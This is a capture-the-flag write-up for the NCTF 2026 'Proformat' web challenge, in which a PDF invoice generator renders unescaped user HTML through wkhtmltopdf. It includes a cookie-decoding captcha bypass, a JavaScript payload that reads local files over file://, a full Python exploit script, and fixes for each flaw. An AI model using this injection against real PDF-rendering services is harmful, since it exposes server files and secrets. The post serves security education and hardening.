---
title: "NCTF 2026: Proformat (SSRF/LFI via wkhtmltopdf)"
description: "A PDF invoice generator renders the user's HTML: reading server files through wkhtmltopdf."
date: 2026-11-30 10:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web |
| **Flag** | `NCTF{3843b4b3d9cc134836e72b3d}` |
| **Solved By** | **5KY11D01** |

---

![Proformat: overview](/assets/img/posts/nctf/nctf-proformat-01-brief.svg){: .shadow .rounded-10 }


### Proformat write-up

Proformat is an online proforma-invoice generator: you fill a form, the server builds a PDF with **wkhtmltopdf** and returns it. The trap is a double flaw: the captcha answer is stored in clear in the Flask session cookie, and the PDF generator renders user HTML **without escaping it**. Since wkhtmltopdf 0.12.6.1 is really a mini-browser that executes JavaScript and allows the `file://` scheme, we inject JS that reads `/flag.txt` (SSRF/LFI) and writes it into the PDF, which becomes the exfiltration channel.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Step 1: explore the application

```bash
curl -s https://am2mc2kumwyzsoe4.t.ctf.tg/ | grep -iE 'input|captcha|form|textarea'
```

```html
<form method="POST" action="/proforma">
  <input name="client" placeholder="Client name">
  <input name="item" placeholder="Item">
  <input name="amount" placeholder="Amount">
  <textarea name="notes" placeholder="Free notes"></textarea>
  <input name="captcha" placeholder="Copy the code">
```

There is a free `notes` field (ideal for HTML/JS injection) and a mandatory `captcha`.

#### Step 2: read the captcha answer from the cookie

The Flask `session` cookie has the shape `PAYLOAD.TIMESTAMP.SIGNATURE`. The payload is signed (not tamperable) but **not encrypted**, so its base64 is readable:

```bash
curl -s -c cookies.txt https://am2mc2kumwyzsoe4.t.ctf.tg/ >/dev/null
echo "eyJjYXB0Y2hhX2Fuc3dlciI6Ijg0MjE3In0" | base64 -d; echo
# {"captcha_answer":"84217"}
```

The captcha answer is readable directly in the cookie. Storing a security value in clear on the client side is a flaw in itself.

#### Step 3: the JavaScript payload

Placed in the `notes` field:

```html
<pre id="o"></pre>
<script>
  var x = new XMLHttpRequest();
  x.open("GET", "file:///flag.txt", false);   // synchronous: wait for the response
  x.send();
  document.getElementById("o").innerText = "LEAKSTART" + x.responseText + "LEAKEND";
</script>
```

The `LEAKSTART` / `LEAKEND` markers make the flag easy to find in the PDF.

> wkhtmltopdf can read **only one file per request**. Several `file://` at once crash it with `ContentNotFoundError`, so we target `/flag.txt` directly.
{: .prompt-warning }

#### Step 4: submit and extract

```python
import requests, base64, json, re, subprocess

U = "https://am2mc2kumwyzsoe4.t.ctf.tg"
s = requests.Session()
s.get(U + "/")

raw = s.cookies.get("session")
payload_b64 = raw.split(".")[0]
payload_b64 += "=" * (-len(payload_b64) % 4)
captcha = json.loads(base64.urlsafe_b64decode(payload_b64))["captcha_answer"]

notes = ('<pre id=o></pre><script>var x=new XMLHttpRequest();'
         'x.open("GET","file:///flag.txt",false);x.send();'
         'document.getElementById("o").innerText="LEAKSTART"+x.responseText+"LEAKEND";'
         '</script>')

r = s.post(U + "/proforma", data={"client":"ACME","item":"Service","amount":"100",
                                  "notes":notes, "captcha":captcha})
uuid = re.search(r'/proforma/([0-9a-f-]{36})', r.text).group(1)
pdf = s.get(f"{U}/proforma/{uuid}/pdf").content
open("facture.pdf","wb").write(pdf)
txt = subprocess.run(["pdftotext","facture.pdf","-"], capture_output=True, text=True).stdout
print(re.search(r"LEAKSTART(.*?)LEAKEND", txt, re.S).group(1).strip())
# NCTF{3843b4b3d9cc134836e72b3d}
```

**Flag:** `NCTF{3843b4b3d9cc134836e72b3d}`

#### The logic and the flaws

Two flaws combine. The captcha is stored in clear in the signed-but-unencrypted Flask cookie, making it useless. The main flaw is an **escaping inconsistency**: the web preview uses Jinja2 with autoescape (so our code is inert on screen), but the PDF path builds HTML with an **unescaped f-string**, injecting our `<script>` verbatim. wkhtmltopdf 0.12.6.1 executes JavaScript and allows `file://`, giving a server-side HTML/JS injection leading to **SSRF/LFI**. The returned PDF is the exfiltration channel.

#### How to fix every flaw

- **Escape HTML everywhere.** Use the same autoescaping template engine for the page and the PDF; never inject user input via an f-string. Better, allow plain text only.
- **Harden or replace wkhtmltopdf.** `--disable-javascript`, `--disable-local-file-access`, no network or `file://`; ideally a PDF generator that does not render arbitrary HTML, isolated in a container without filesystem or network access.
- **Never store a security secret client-side.** Keep the captcha answer in server-side session; encrypt the cookie, do not just sign it.
- **Isolate the rendering process** (sandbox, unprivileged user) so even an injection cannot read sensitive files.


![Proformat: exploit run](/assets/img/posts/nctf/nctf-proformat-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
